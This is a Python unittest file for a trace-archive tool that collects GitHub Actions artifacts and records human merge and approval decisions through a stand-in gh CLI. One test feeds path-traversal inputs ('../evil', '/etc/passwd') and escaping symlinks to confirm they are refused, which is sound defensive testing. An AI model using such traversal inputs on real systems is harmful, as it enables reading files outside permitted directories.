# SPDX-License-Identifier: LicenseRef-HookProbe-HRL-1.0
"""The trace archive (ADR 0085 Amendment A1.1) and the person's merge (A1.3): tools/factory/archive.py and
.github/workflows/factory-archive.yml. gh is a stand-in throughout and the artifacts are built here; nothing
reaches GitHub."""
import contextlib
import hashlib
import io
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), ".."))
import archive  # noqa: E402
import checkpoint  # noqa: E402
import metrics  # noqa: E402

tr = metrics.tracemod()
ROOT = os.path.abspath(os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", ".."))
WF = os.path.join(ROOT, ".github", "workflows", "factory-archive.yml")
REPO = "hookprobe/hookprobe"
RUN_TYPE = {"kind": "factory", "type": "docs-fix", "attempt": 1, "correlation_id": "issue:5"}


def make_artifact(d: str, rid: int, blobs=(), pr: int = None, tid: str = None) -> str:
    """A published factory-trace artifact in d: trace.jsonl (job.started, pr.opened naming each blob by digest,
    job.ended) and files/<sha256> for each blob. Returns the trace id."""
    tid = tid or tr.trace_id(REPO, rid)
    root = tr.attempt_span_id(tid, 1)
    os.makedirs(os.path.join(d, "files"), exist_ok=True)
    em = tr.Emitter(os.path.join(d, "trace.jsonl"), "propose", tid, RUN_TYPE, {"kind": "job", "id": "propose"}, env={})
    span = "spn_" + "a1" * 8
    em.emit("job.started", "started", span_id=span, parent_span_id=root)
    attrs = {"url": f"https://github.com/{REPO}/pull/{pr}"} if pr else {}
    em.emit("pr.opened" if pr else "budget.checked", "ok", span_id=span, parent_span_id=root,
            actor={"kind": "bot", "id": "github-actions"},
            outputs=[{"digest": tr.digest(b), "role": f"out{i}"} for i, b in enumerate(blobs)], attrs=attrs)
    em.emit("job.ended", "ok", span_id=span, parent_span_id=root)
    for b in blobs:
        with open(os.path.join(d, "files", hashlib.sha256(b).hexdigest()), "wb") as f:
            f.write(b)
    return tid


class StandIn:
    """gh: the run listing (per workflow), each run's created_at, `run download` from prepared artifact
    directories, `pr view`, and a PR's issue events."""

    def __init__(self, runs=None, artifacts=None, prs=None, closes=None):
        self.runs = runs or {}            # workflow -> [run id]
        self.artifacts = artifacts or {}  # run id -> directory (missing = no artifact)
        self.prs = prs or {}              # number -> gh pr view JSON
        self.closes = closes or {}        # number -> [{"created_at", "login", "type"}]
        self.reviews = {}                 # number -> [APPROVED review as REVIEWS_JQ gives it], or an exception
        self.auto_merge = {}              # number -> how many auto-merge-enabled timeline events, or an exception
        self.head_runs = {}               # head sha -> [ci.yml run {id, head_sha, created_at, jobs: [...]}], or an
        #                                   exception (ADR 0085 A4); a head not named has no run
        self.calls = []

    def __call__(self, args):
        self.calls.append(list(args))
        assert args[0] == "gh"
        a = args[1:]
        if a[0] == "api" and "/actions/workflows/ci.yml/runs?head_sha=" in a[1]:
            assert "-X" not in a and "--method" not in a, a
            got = self.head_runs.get(re.search(r"head_sha=([0-9a-f]+)", a[1]).group(1), [])
            if isinstance(got, Exception):
                raise got
            runs = [{k: r[k] for k in ("id", "head_sha", "created_at")} for r in got]
            return json.dumps([len(runs), runs]).encode()
        if a[0] == "api" and re.match(r"^repos/[^/]+/[^/]+/actions/runs/\d+/jobs\?filter=all", a[1]):
            rid = int(a[1].split("/")[-2])
            run = next(r for got in self.head_runs.values() if isinstance(got, list) for r in got if r["id"] == rid)
            if isinstance(run["jobs"], Exception):
                raise run["jobs"]
            return json.dumps([len(run["jobs"]), run["jobs"]]).encode()
        if a[0] == "api" and "/actions/workflows/" in " ".join(a):
            q = next(x for x in a if x.startswith("repos/"))
            wf = re.search(r"/workflows/([^/]+)/runs", q).group(1)
            concl = re.search(r"status=([a-z_]+)", q).group(1)
            ids = self.runs.get(wf, []) if concl == "success" else []
            if "--paginate" in a:
                return json.dumps({"total": len(ids), "runs": [{"id": i, "status": "completed",
                                                                "conclusion": "success"} for i in ids]}).encode()
            return str(len(ids)).encode()
        if a[0] == "api" and re.match(r"^repos/[^/]+/[^/]+/actions/runs/\d+$", a[1]):
            return json.dumps({"created_at": "2026-12-14T10:00:00Z", "conclusion": "success"}).encode()
        if a[0] == "api" and a[1].endswith("/reviews"):
            assert a[1].startswith(f"repos/{REPO}/pulls/") and "--paginate" in a and "-X" not in a, a
            got = self.reviews.get(int(a[1].split("/")[-2]), [])
            if isinstance(got, Exception):
                raise got
            return "".join(json.dumps(r) + "\n" for r in got).encode()
        if a[0] == "api" and a[1].endswith("/timeline"):
            assert a[1].startswith(f"repos/{REPO}/issues/") and "-X" not in a and archive.AUTO_MERGE_EVENTS_JQ in a, a
            got = self.auto_merge.get(int(a[1].split("/")[-2]), 0)
            if isinstance(got, Exception):
                raise got
            return f"{got}\n".encode()
        if a[0] == "api" and a[1].endswith("/events"):
            n = int(a[1].split("/")[-2])
            return "".join(json.dumps(c) + "\n" for c in self.closes.get(n, [])).encode()
        if a[:2] == ["run", "download"]:
            rid = int(a[2])
            if rid not in self.artifacts:
                raise subprocess.CalledProcessError(1, args)
            shutil.copytree(self.artifacts[rid], a[a.index("-D") + 1], symlinks=True)
            return b""
        if a[:2] == ["pr", "view"]:
            return json.dumps(self.prs[int(a[2])]).encode()
        raise AssertionError(f"unexpected gh call {args}")


def merged(n, login="homepods", is_bot=False):
    return {"number": n, "url": f"https://github.com/{REPO}/pull/{n}", "state": "MERGED",
            "mergedAt": "2026-12-15T09:29:03Z", "mergedBy": {"login": login, "is_bot": is_bot},
            "mergeCommit": {"oid": "4fc8f461493de156c8b5ee819dda3c7b1ee15ab1"}, "closedAt": "2026-12-15T09:29:03Z",
            "headRefName": "factory/docs-fix-5-1-1", "headRefOid": HEAD}


HEAD = "a" * 40
EARLIER = "b" * 40


def review(rid, commit, login="homepods", at="2026-12-15T09:00:00Z", kind="User"):
    return {"id": rid, "login": login, "type": kind, "commit_id": commit, "submitted_at": at}


def job(name, conclusion="success", at="2026-12-15T09:10:00Z", sha=HEAD, jid=1):
    return {"id": jid, "name": name, "head_sha": sha, "status": "completed", "conclusion": conclusion,
            "completed_at": at}


def ci_run(rid, sha, jobs, created="2026-12-15T07:00:00Z"):
    return {"id": rid, "head_sha": sha, "created_at": created, "jobs": jobs}


class Base(unittest.TestCase):
    def setUp(self):
        self.t = tempfile.mkdtemp(prefix="archive-test-")
        self.addCleanup(shutil.rmtree, self.t, True)
        self.arch = os.path.join(self.t, "repo", "docs", "factory", "traces", "archive")
        self.hand = os.path.join(self.t, "repo", "docs", "factory", "traces")
        os.makedirs(self.arch)
        self.out = os.path.join(self.t, "out")
        # the archive's sibling, as in the repository; never the repository's own (a committed checkpoint there
        # must not change what these tests see)
        self.cps = os.path.join(self.t, "repo", "docs", "factory", "traces", "checkpoints")
        orig = archive.CHECKPOINTS
        archive.CHECKPOINTS = self.cps
        self.addCleanup(setattr, archive, "CHECKPOINTS", orig)

    def art(self, rid, *blobs, pr=None, tid=None):
        d = os.path.join(self.t, "art", str(rid))
        make_artifact(d, rid, blobs, pr, tid)
        return d

    def collect(self, gh, **kw):
        return archive.collect("2026-12-14", "2026-12-15", self.out, REPO, gh, archive_dir=self.arch,
                               traces_dir=self.hand, env={}, say=lambda *_: None, **kw)

    def run_line(self, res, rid):
        return next(d for d in res["index"] if d.get("run") == rid)


# ---------------------------------------------------------------- collect
class Collect(Base):
    def test_a_valid_trace_is_archived_byte_for_byte_with_its_files(self):
        d = self.art(101, b"prompt text\n", b"patch bytes\n")
        gh = StandIn({"factory.yml": [101]}, {101: d})
        res = self.collect(gh)
        tid = tr.trace_id(REPO, 101)
        line = self.run_line(res, 101)
        self.assertEqual(line["status"], "archived")
        self.assertEqual(line["problems"], [])
        self.assertEqual(line["files"], 2)
        self.assertEqual(line["path"], f"docs/factory/traces/archive/2026-12/{tid}/")
        base = os.path.join(self.out, "2026-12", tid)
        with open(os.path.join(d, "trace.jsonl"), "rb") as a, open(os.path.join(base, "trace.jsonl"), "rb") as b:
            self.assertEqual(a.read(), b.read())
        self.assertEqual(line["head"], tr.head_digest(tr.read_lines(os.path.join(base, "trace.jsonl"))))
        for b in (b"prompt text\n", b"patch bytes\n"):
            self.assertTrue(os.path.isfile(os.path.join(base, "files", hashlib.sha256(b).hexdigest())))
        with open(os.path.join(self.out, "index.jsonl")) as f:
            idx = [json.loads(x) for x in f]
        self.assertEqual([x["trace_id"] for x in idx if x["entry"] == "run"], [tid])
        for k in ("trace_id", "run", "workflow", "status", "problems", "not_archived"):
            self.assertIn(k, idx[0])
        self.assertEqual(archive.check(self.out), [])
        # read-only: no gh call but GETs, downloads and views
        for c in gh.calls:
            self.assertIn(c[1], ("api", "run"))
            if c[1] == "api":
                self.assertNotIn("-X", c)
                self.assertNotIn("--method", c)

    def test_caps_per_run_and_in_total(self):
        a, b, c = b"a" * 600, b"b" * 600, b"c" * 600
        d1, d2 = self.art(201, a, b), self.art(202, c)
        orig = (archive.FILES_PER_RUN, archive.FILES_TOTAL)
        archive.FILES_PER_RUN, archive.FILES_TOTAL = 1000, 1000
        try:
            res = self.collect(StandIn({"factory.yml": [201, 202]}, {201: d1, 202: d2}))
        finally:
            archive.FILES_PER_RUN, archive.FILES_TOTAL = orig
        r1, r2 = self.run_line(res, 201), self.run_line(res, 202)
        self.assertEqual(r1["files"], 1)
        self.assertEqual([x["reason"] for x in r1["not_archived"]], ["over the per-run cap of 1000 bytes"])
        self.assertEqual(r2["files"], 0)
        self.assertEqual([x["reason"] for x in r2["not_archived"]], ["over the total cap of 1000 bytes"])
        self.assertEqual(r2["status"], "archived")   # the trace itself is kept; its file is named, not dropped

    def test_a_file_whose_bytes_do_not_match_its_digest_is_not_copied(self):
        d = self.art(301, b"the real bytes\n")
        name = hashlib.sha256(b"the real bytes\n").hexdigest()
        with open(os.path.join(d, "files", name), "wb") as f:
            f.write(b"other bytes\n")
        res = self.collect(StandIn({"factory.yml": [301]}, {301: d}))
        line = self.run_line(res, 301)
        self.assertEqual(line["files"], 0)
        self.assertEqual(line["not_archived"], [{"name": name, "reason": "its bytes do not match its digest"}])
        self.assertFalse(os.path.exists(os.path.join(self.out, "2026-12", tr.trace_id(REPO, 301), "files", name)))

    def test_a_file_no_event_names_and_a_badly_named_file_are_not_copied(self):
        d = self.art(302)
        stray = b"nobody named me\n"
        with open(os.path.join(d, "files", hashlib.sha256(stray).hexdigest()), "wb") as f:
            f.write(stray)
        with open(os.path.join(d, "files", "notes.txt"), "wb") as f:
            f.write(b"x")
        line = self.run_line(self.collect(StandIn({"factory.yml": [302]}, {302: d})), 302)
        self.assertEqual(sorted(x["reason"] for x in line["not_archived"]),
                         ["its name is not a sha256 digest", "no event of the trace names it"])
        self.assertEqual(line["files"], 0)

    def test_an_invalid_trace_is_archived_as_it_is_with_its_problem_named(self):
        d = self.art(401, b"x\n")
        p = os.path.join(d, "trace.jsonl")
        with open(p, encoding="utf-8") as f:
            lines = f.read().splitlines()
        lines.pop(1)                             # a deleted line: the chain and seq break
        with open(p, "w", encoding="utf-8") as f:
            f.write("\n".join(lines) + "\n")
        with open(p, "rb") as f:
            published = f.read()
        res = self.collect(StandIn({"factory.yml": [401]}, {401: d}))
        line = self.run_line(res, 401)
        self.assertEqual(line["status"], "archived_invalid")
        self.assertTrue(any("seq jumps" in x or "chain" in x for x in line["problems"]), line["problems"])
        with open(os.path.join(self.out, "2026-12", tr.trace_id(REPO, 401), "trace.jsonl"), "rb") as f:
            self.assertEqual(f.read(), published)  # never repaired

    def test_a_path_escape_is_refused(self):
        # a trace that claims another id never chooses the directory; a linked file and a linked trace are refused
        d = self.art(501, b"secret-ish\n", tid="trc_" + "f" * 32)
        name = hashlib.sha256(b"secret-ish\n").hexdigest()
        target = os.path.join(self.t, "outside")
        with open(target, "wb") as f:
            f.write(b"secret-ish\n")
        os.unlink(os.path.join(d, "files", name))
        os.symlink(target, os.path.join(d, "files", name))
        line = self.run_line(self.collect(StandIn({"factory.yml": [501]}, {501: d})), 501)
        self.assertEqual(line["status"], "archived_invalid")
        self.assertTrue(any("not trc_" in x for x in line["problems"]), line["problems"])
        self.assertTrue(os.path.isdir(os.path.join(self.out, "2026-12", tr.trace_id(REPO, 501))))
        self.assertFalse(os.path.exists(os.path.join(self.out, "2026-12", "trc_" + "f" * 32)))
        self.assertEqual([x["reason"] for x in line["not_archived"]], ["not read: a link"])
        for rel in ("../evil", "2026-12/../../evil", "/etc/passwd", "2026-12/trc_" + "0" * 32 + "/files/../../x",
                    "2026-12/trc_" + "0" * 32 + "/run.sh", "2026-13/trc_" + "0" * 32 + "/trace.jsonl"):
            with self.assertRaises(archive.Refused, msg=rel):
                archive.safe_path(self.out, rel)
        # a link inside the output tree is refused too
        os.makedirs(os.path.join(self.t, "elsewhere"))
        os.symlink(os.path.join(self.t, "elsewhere"), os.path.join(self.out, "2026-11"))
        with self.assertRaises(archive.Refused):
            archive.safe_path(self.out, "2026-11/trc_" + "0" * 32 + "/trace.jsonl")

    def test_a_linked_trace_is_not_read(self):
        d = self.art(502)
        real = os.path.join(self.t, "real-trace.jsonl")
        shutil.move(os.path.join(d, "trace.jsonl"), real)
        os.symlink(real, os.path.join(d, "trace.jsonl"))
        line = self.run_line(self.collect(StandIn({"factory.yml": [502]}, {502: d})), 502)
        self.assertEqual(line["status"], "not_archived")
        self.assertFalse(os.path.exists(os.path.join(self.out, "2026-12", tr.trace_id(REPO, 502))))

    def test_dedupe_against_the_archive_and_the_hand_committed_traces(self):
        a1, a2, a3 = self.art(601), self.art(602), self.art(603)
        t1, t2 = tr.trace_id(REPO, 601), tr.trace_id(REPO, 602)
        os.makedirs(os.path.join(self.arch, "2026-12", t1))
        shutil.copy(os.path.join(a1, "trace.jsonl"), os.path.join(self.arch, "2026-12", t1, "trace.jsonl"))
        shutil.copy(os.path.join(a2, "trace.jsonl"), os.path.join(self.hand, "0009-issue-5.jsonl"))
        gh = StandIn({"factory.yml": [601, 602], "autoheal.yml": [603]}, {601: a1, 602: a2, 603: a3})
        res = self.collect(gh)
        self.assertEqual(sorted((s["run"], s["why"]) for s in res["skipped"]),
                         [(601, "already archived"), (602, "committed by hand")])
        self.assertEqual([d["run"] for d in res["index"] if d["entry"] == "run"], [603])
        downloaded = [c[3] for c in gh.calls if c[1:3] == ["run", "download"]]
        self.assertEqual(downloaded, ["603"])
        self.assertEqual(self.run_line(res, 603)["workflow"], "autoheal.yml")
        self.assertNotIn(t2, [d.get("trace_id") for d in res["index"]])

    def test_a_run_with_no_artifact_is_listed_not_archived(self):
        res = self.collect(StandIn({"factory.yml": [701]}, {}))
        line = self.run_line(res, 701)
        self.assertEqual(line["status"], "no_trace")
        self.assertEqual(archive.payload(self.out), [])
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            self.assertEqual(archive.main(["new", "--dir", self.out]), 0)
        self.assertEqual(buf.getvalue(), "false\n")

    def test_bad_window_and_a_used_output_directory_are_refused(self):
        for since, until in (("2026-12-15", "2026-12-14"), ("2026-12-1", "2026-12-15"), ("2026-01-01", "2026-12-15")):
            with self.assertRaises(ValueError):
                archive.collect(since, until, self.out, REPO, StandIn(), archive_dir=self.arch, traces_dir=self.hand)
        os.makedirs(self.out)
        with open(os.path.join(self.out, "x"), "w") as f:
            f.write("x")
        with self.assertRaises(ValueError):
            self.collect(StandIn())


# ---------------------------------------------------------------- decisions (A1.3)
class Decisions(Base):
    def collected(self, rid, pr, prs, closes=None):
        d = self.art(rid, b"body\n", pr=pr)
        gh = StandIn({"factory.yml": [rid]}, {rid: d}, prs, closes)
        self.collect(gh)
        return gh, tr.trace_id(REPO, rid)

    def decide(self, gh):
        return archive.decisions(self.out, REPO, gh, archive_dir=self.arch, env={}, say=lambda *_: None)

    def test_merged_by_a_person_writes_human_merged_once(self):
        gh, tid = self.collected(801, 2477, {2477: merged(2477)})
        tpath = os.path.join(self.out, "2026-12", tid, "trace.jsonl")
        with open(tpath, "rb") as f:
            before = f.read()
        got = self.decide(gh)
        self.assertEqual(len(got), 1)
        self.assertEqual((got[0]["event"], got[0]["actor"]), ("human.merged", "person:homepods"))
        ap = os.path.join(self.out, "2026-12", tid, "append.jsonl")
        lines = tr.read_lines(ap)
        self.assertEqual(len(lines), 1)
        ev = json.loads(lines[0])
        self.assertEqual(ev["op"], {"name": "human.merged", "status": "ok"})
        self.assertEqual(ev["actor"], {"kind": "person", "id": "homepods"})
        self.assertEqual(ev["producer"], "archive")
        self.assertEqual(ev["attrs"]["source"], "github-pull-request")
        self.assertEqual(ev["attrs"]["merge_commit"], "4fc8f461493de156c8b5ee819dda3c7b1ee15ab1")
        self.assertEqual(ev["time"]["occurred_at"], "2026-12-15T09:29:03Z")
        self.assertEqual(tr.validate(lines), [])
        self.assertEqual(tr.validate(tr.read_lines(tpath) + lines), [])   # the trace with its append is valid
        with open(tpath, "rb") as f:
            self.assertEqual(f.read(), before)                             # trace.jsonl untouched
        self.assertEqual(self.decide(gh), [])                              # once
        self.assertEqual(len(tr.read_lines(ap)), 1)
        # and once across weeks: the append already in the archive suppresses a second one
        out2 = os.path.join(self.t, "out2")
        shutil.copytree(os.path.join(self.out, "2026-12"), os.path.join(self.arch, "2026-12"))
        self.assertEqual(archive.decisions(out2, REPO, gh, archive_dir=self.arch, env={}, say=lambda *_: None), [])
        self.assertEqual(archive.check(self.out), [])

    def test_a_bot_merger_is_recorded_as_a_bot_never_a_person(self):
        said = []
        gh, tid = self.collected(802, 2500, {2500: merged(2500, "github-actions[bot]", True)})
        got = archive.decisions(self.out, REPO, gh, archive_dir=self.arch, env={}, say=said.append)
        self.assertEqual(got[0]["actor"], "bot:github-actions[bot]")
        self.assertIn("not a person", got[0]["note"])
        ev = json.loads(tr.read_lines(os.path.join(self.out, "2026-12", tid, "append.jsonl"))[0])
        self.assertEqual(ev["actor"], {"kind": "bot", "id": "github-actions[bot]"})
        self.assertTrue(any("bot" in s for s in said))
        # a login GitHub flags as a bot without the suffix is a bot too
        self.assertEqual(archive._actor("renovate", True), {"kind": "bot", "id": "renovate"})

    def test_closed_names_who_closed_it_and_open_waits(self):
        closed = dict(merged(2600), state="CLOSED", mergedAt=None, mergedBy=None, mergeCommit=None)
        gh, tid = self.collected(803, 2600, {2600: closed},
                                 {2600: [{"created_at": "2026-12-15T10:00:00Z", "login": "homepods", "type": "User"}]})
        got = self.decide(gh)
        self.assertEqual((got[0]["event"], got[0]["actor"], got[0]["merge_commit"]), ("human.closed", "person:homepods", None))
        # open: nothing is written, and a closed PR whose closer GitHub does not report gets nothing either
        out_open = os.path.join(self.t, "open")
        d = self.art(804, pr=2700)
        gh3 = StandIn({"factory.yml": [804]}, {804: d}, {2700: dict(merged(2700), state="OPEN")})
        archive.collect("2026-12-14", "2026-12-15", out_open, REPO, gh3, archive_dir=self.arch, traces_dir=self.hand,
                        env={}, say=lambda *_: None)
        self.assertEqual(archive.decisions(out_open, REPO, gh3, archive_dir=self.arch, env={}, say=lambda *_: None), [])
        gh3.prs[2700] = dict(merged(2700), state="CLOSED", mergedBy=None)
        self.assertEqual(archive.decisions(out_open, REPO, gh3, archive_dir=self.arch, env={}, say=lambda *_: None), [])

    # VAE v1 M7: approvals bound to the patch
    def approved(self, rid, pr, reviews):
        gh, tid = self.collected(rid, pr, {pr: merged(pr)})
        gh.reviews[pr] = reviews
        got = self.decide(gh)
        ap = os.path.join(self.out, "2026-12", tid, "append.jsonl")
        evs = [json.loads(x) for x in tr.read_lines(ap)] if os.path.exists(ap) else []
        return got, evs, gh, tid

    def test_an_approval_of_the_merged_head_matches(self):
        got, evs, gh, tid = self.approved(811, 2911, [review(70, HEAD)])
        self.assertEqual([e["op"]["name"] for e in evs], ["human.approved", "human.merged"])
        a, m = evs
        self.assertEqual(a["actor"], {"kind": "person", "id": "homepods"})
        self.assertEqual(a["attrs"]["pr"], 2911)
        self.assertEqual((a["attrs"]["review_id"], a["attrs"]["commit"]), (70, HEAD))
        self.assertEqual(a["time"]["occurred_at"], "2026-12-15T09:00:00Z")
        self.assertEqual((m["attrs"]["approved_commit"], m["attrs"]["approved_matches_head"], m["attrs"]["head_commit"]),
                         (HEAD, True, HEAD))
        self.assertEqual((got[0]["approvals"], got[0]["approved_matches_head"]), (1, True))
        self.assertEqual(tr.validate(tr.read_lines(os.path.join(self.out, "2026-12", tid, "append.jsonl"))), [])
        self.assertTrue(any(c[2].endswith("/pulls/2911/reviews") for c in gh.calls if c[1] == "api"))
        self.assertEqual(archive.check(self.out), [])

    def test_a_pr_changed_after_approval_is_approved_x_merged_y(self):
        # approved at EARLIER, then a push: the newest approval is still EARLIER, the merged head is HEAD
        got, evs, _, _ = self.approved(812, 2912, [review(71, EARLIER, "alice"),
                                                   review(72, EARLIER, "homepods", at="2026-12-15T09:10:00Z")])
        self.assertEqual([e["op"]["name"] for e in evs], ["human.approved", "human.approved", "human.merged"])
        self.assertEqual(evs[-1]["attrs"]["approved_commit"], EARLIER)
        self.assertIs(evs[-1]["attrs"]["approved_matches_head"], False)
        self.assertIs(got[0]["approved_matches_head"], False)

    def test_the_newest_approval_decides(self):
        # a later approval of the head covers it
        _, evs, _, _ = self.approved(813, 2913, [review(73, EARLIER, at="2026-12-15T08:00:00Z"),
                                                 review(74, HEAD, "alice", at="2026-12-15T09:20:00Z")])
        self.assertIs(evs[-1]["attrs"]["approved_matches_head"], True)

    def test_no_approval_is_null_never_false(self):
        got, evs, _, _ = self.approved(814, 2914, [])
        self.assertEqual([e["op"]["name"] for e in evs], ["human.merged"])
        self.assertEqual((evs[0]["attrs"]["approved_commit"], evs[0]["attrs"]["approved_matches_head"]), (None, None))
        self.assertEqual(got[0]["approvals"], 0)

    def test_unreadable_reviews_write_nothing_and_wait(self):
        got, evs, gh, tid = self.approved(815, 2915, subprocess.CalledProcessError(1, ["gh"]))
        self.assertEqual((got, evs), ([], []))
        for bad in ([dict(review(75, HEAD), commit_id="short")], [dict(review(76, HEAD), login=None)],
                    [dict(review(77, HEAD), id="x")]):
            gh.reviews[2915] = bad
            self.assertEqual(self.decide(gh), [])
        gh.reviews[2915] = [review(78, HEAD)]
        self.assertEqual(len(self.decide(gh)), 1)    # a later archive writes it

    def test_a_bot_approval_is_a_bot(self):
        _, evs, _, _ = self.approved(816, 2916, [review(79, HEAD, "dependabot[bot]", kind="Bot")])
        self.assertEqual(evs[0]["actor"], {"kind": "bot", "id": "dependabot[bot]"})

    # ADR 0085 A4: a single operator's binding, the person's merge of a head whose required checks passed on it
    def checked(self, rid, pr, runs):
        self.out = os.path.join(self.t, f"out-{rid}")      # one collection per case
        gh, tid = self.collected(rid, pr, {pr: merged(pr)})
        if isinstance(runs, Exception):
            gh.head_runs[HEAD] = runs
        else:
            for r in runs:
                gh.head_runs.setdefault(r["head_sha"], []).append(r)
        got = self.decide(gh)
        ap = os.path.join(self.out, "2026-12", tid, "append.jsonl")
        evs = [json.loads(x) for x in tr.read_lines(ap)] if os.path.exists(ap) else []
        return got, evs, gh, tid

    # ADR 0084 A1: a proposal the factory opened with auto-merge is not recorded as a person's merge decision
    def test_a_factory_auto_merge_says_so(self):
        got, evs, gh, tid = self.checked(831, 2931, [ci_run(911, HEAD, [job("ci-ok")])])
        self.assertNotIn("merge_mode", evs[-1]["attrs"])                    # no marker: the timeline is not even read
        self.assertFalse([c for c in gh.calls if c[1] == "api" and c[2].endswith("/timeline")])
        self.out = os.path.join(self.t, "out-832")
        gh, tid = self.collected(832, 2932, {2932: dict(merged(2932), body="text\n" + archive.AUTO_MERGE_MARK + "\n")})
        gh.head_runs.setdefault(HEAD, []).append(ci_run(912, HEAD, [job("ci-ok")]))
        gh.auto_merge[2932] = subprocess.CalledProcessError(1, ["gh"])
        self.assertEqual(self.decide(gh), [])                               # unreadable: nothing written, tried again
        gh.auto_merge[2932] = 0                                              # the marker alone proves nothing
        self.assertNotIn("merge_mode", self.decide(gh)[0])
        self.out = os.path.join(self.t, "out-833")
        gh, tid = self.collected(833, 2933, {2933: dict(merged(2933), body=archive.AUTO_MERGE_MARK)})
        gh.head_runs.setdefault(HEAD, []).append(ci_run(913, HEAD, [job("ci-ok")]))
        gh.auto_merge[2933] = 1
        self.decide(gh)
        ap = os.path.join(self.out, "2026-12", tid, "append.jsonl")
        m = [json.loads(x) for x in tr.read_lines(ap)][-1]["attrs"]
        self.assertEqual((m["merge_mode"], m["merged_head_verified"]), ("factory_auto_merge", True))
        self.assertIn("the person's act is the label", m["note"])
        self.assertEqual(tr.validate(tr.read_lines(ap)), [])

    def test_a_verified_head_binds_the_merge(self):
        got, evs, gh, tid = self.checked(821, 2921, [ci_run(901, HEAD, [job("ci-ok")])])
        m = evs[-1]["attrs"]
        self.assertEqual((m["head_checks"], m["merged_head_verified"]), ({"ci-ok": "success"}, True))
        self.assertEqual((m["approved_commit"], m["approved_matches_head"]), (None, None))   # no approval: as before
        self.assertEqual((got[0]["head_checks"], got[0]["merged_head_verified"]), ({"ci-ok": "success"}, True))
        self.assertEqual(tr.validate(tr.read_lines(os.path.join(self.out, "2026-12", tid, "append.jsonl"))), [])
        asked = [c[2] for c in gh.calls if c[1] == "api"]
        self.assertIn(f"repos/{REPO}/actions/workflows/ci.yml/runs?head_sha={HEAD}&per_page=100", asked)
        self.assertIn(f"repos/{REPO}/actions/runs/901/jobs?filter=all&per_page=100", asked)
        self.assertEqual(archive.check(self.out), [])

    def test_a_failing_required_check_is_false(self):
        _, evs, _, _ = self.checked(822, 2922, [ci_run(902, HEAD, [job("ci-ok", "failure"), job("g0", jid=2)])])
        self.assertEqual((evs[-1]["attrs"]["head_checks"], evs[-1]["attrs"]["merged_head_verified"]),
                         ({"ci-ok": "failure"}, False))

    def test_the_newest_result_before_the_merge_decides(self):
        # failed, then re-run green before the merge: verified; green only after the merge: not what the merge saw
        _, evs, _, _ = self.checked(823, 2923, [ci_run(903, HEAD, [job("ci-ok", "failure", at="2026-12-15T08:00:00Z"),
                                                                   job("ci-ok", at="2026-12-15T09:00:00Z", jid=2)])])
        self.assertIs(evs[-1]["attrs"]["merged_head_verified"], True)
        _, evs, _, _ = self.checked(824, 2924, [ci_run(904, HEAD, [job("ci-ok", "failure", at="2026-12-15T08:00:00Z"),
                                                                   job("ci-ok", at="2026-12-15T10:00:00Z", jid=2)])])
        self.assertEqual(evs[-1]["attrs"]["head_checks"], {"ci-ok": "failure"})
        _, evs, _, _ = self.checked(825, 2925, [ci_run(905, HEAD, [job("ci-ok", at="2026-12-15T10:00:00Z")])])
        self.assertEqual((evs[-1]["attrs"]["head_checks"], evs[-1]["attrs"]["merged_head_verified"]),
                         ({"ci-ok": archive.NOT_DONE_CHECK}, False))

    def test_a_missing_required_check_is_false(self):
        # a run on the head without the ci-ok job, and no run at all
        _, evs, _, _ = self.checked(826, 2926, [ci_run(906, HEAD, [job("g0")])])
        self.assertEqual((evs[-1]["attrs"]["head_checks"], evs[-1]["attrs"]["merged_head_verified"]),
                         ({"ci-ok": "missing"}, False))
        _, evs, _, _ = self.checked(827, 2927, [])
        self.assertEqual((evs[-1]["attrs"]["head_checks"], evs[-1]["attrs"]["merged_head_verified"]),
                         ({"ci-ok": "missing"}, False))

    def test_checks_that_passed_on_an_earlier_commit_only_are_false(self):
        # ci-ok green on EARLIER, then a push: the merged head HEAD has no run, so nothing passed on it
        _, evs, gh, _ = self.checked(828, 2928, [ci_run(908, EARLIER, [job("ci-ok", sha=EARLIER)])])
        self.assertEqual((evs[-1]["attrs"]["head_checks"], evs[-1]["attrs"]["merged_head_verified"]),
                         ({"ci-ok": "missing"}, False))
        self.assertFalse(any("runs/908/jobs" in c[2] for c in gh.calls if c[1] == "api"))
        # a job record of another commit inside a run listed for the head is not counted either
        _, evs, _, _ = self.checked(829, 2929, [ci_run(909, HEAD, [job("ci-ok", sha=EARLIER)])])
        self.assertIs(evs[-1]["attrs"]["merged_head_verified"], False)

    def test_unreadable_checks_write_nothing_and_wait(self):
        got, evs, gh, tid = self.checked(830, 2930, subprocess.CalledProcessError(1, ["gh"]))
        self.assertEqual((got, evs), ([], []))      # never a false: the decision waits, as for unread approvals
        for bad in ([ci_run(910, HEAD, subprocess.CalledProcessError(1, ["gh"]))],
                    [ci_run(911, HEAD, [dict(job("ci-ok"), conclusion=None)])],
                    [dict(ci_run(912, HEAD, []), created_at=None)]):
            gh.head_runs[HEAD] = bad
            self.assertEqual(self.decide(gh), [])
        gh.head_runs[HEAD] = [ci_run(913, HEAD, [job("ci-ok")])]
        got = self.decide(gh)                        # a later archive writes it
        self.assertEqual((len(got), got[0]["merged_head_verified"]), (1, True))

    def test_an_unknown_head_is_null_and_written(self):
        gh, tid = self.collected(831, 2931, {2931: dict(merged(2931), headRefOid=None)})
        got = self.decide(gh)
        self.assertEqual((got[0]["head_checks"], got[0]["merged_head_verified"]), (None, None))
        self.assertFalse(any("head_sha=" in c[2] for c in gh.calls if c[1] == "api"))

    def test_an_approval_and_a_verified_head_are_both_recorded(self):
        gh, tid = self.collected(832, 2932, {2932: merged(2932)})
        gh.reviews[2932] = [review(80, HEAD, "alice")]
        gh.head_runs[HEAD] = [ci_run(914, HEAD, [job("ci-ok")])]
        self.decide(gh)
        evs = [json.loads(x) for x in tr.read_lines(os.path.join(self.out, "2026-12", tid, "append.jsonl"))]
        self.assertEqual([e["op"]["name"] for e in evs], ["human.approved", "human.merged"])
        self.assertEqual((evs[-1]["attrs"]["approved_matches_head"], evs[-1]["attrs"]["merged_head_verified"]),
                         (True, True))

    def test_the_required_check_is_ci_yml_final_job(self):
        with open(os.path.join(ROOT, ".github", "workflows", "ci.yml"), encoding="utf-8") as f:
            ci = f.read()
        self.assertEqual(archive.REQUIRED_CHECKS, (("ci.yml", "ci-ok"),))
        self.assertIn("ci-ok           the ONE required status check", ci)
        self.assertRegex(ci, r"\n  ci-ok:\n    name: ci-ok\n")

